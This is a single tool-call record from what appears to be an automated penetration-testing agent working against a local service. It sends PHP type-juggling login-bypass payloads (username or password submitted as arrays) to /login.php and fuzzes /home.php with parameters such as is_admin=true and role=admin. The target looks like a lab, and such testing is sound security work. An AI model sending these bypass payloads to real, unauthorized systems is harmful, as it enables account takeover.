# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_array_password","params":{"max-body-size":1200,"packet":"POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\nConnection: close\r\n\r\nusername=admin\u0026password[]=x","redirect-times":0,"timeout":10},"reason":"测试 password 传数组导致 strcmp/比较函数返回 NULL 的 PHP 类型混淆绕过","tool_name":"do_http_request"},{"identifier":"login_array_username","params":{"max-body-size":1200,"packet":"POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\nConnection: close\r\n\r\nusername[]=admin\u0026password=x","redirect-times":0,"timeout":10},"reason":"测试 username 传数组的同样绕过","tool_name":"do_http_request"},{"identifier":"login_nested_password","params":{"max-body-size":1200,"packet":"POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 28\r\nConnection: close\r\n\r\nusername=admin\u0026password[x]=y","redirect-times":0,"timeout":10},"reason":"测试 password 传关联数组的绕过变体","tool_name":"do_http_request"},{"identifier":"home_param_fuzz","params":{"fuzztag":true,"max-body-size":300,"max-requests":12,"packet":"GET /home.php?{{params(q)}} HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: probe\r\nConnection: close\r\n\r\n","redirect-times":0,"timeout":10,"variables":{"q":["admin=1","user=admin","auth=1","logged_in=1","login=1","session=1","PHPSESSID=admin","is_admin=true","role=admin","page=admin","flag=1","access=granted"]}},"reason":"测试 home.php 是否依赖查询参数判定登录态","tool_name":"do_http_request"}],"identifier":"login_type_juggling_and_home_params"}
```

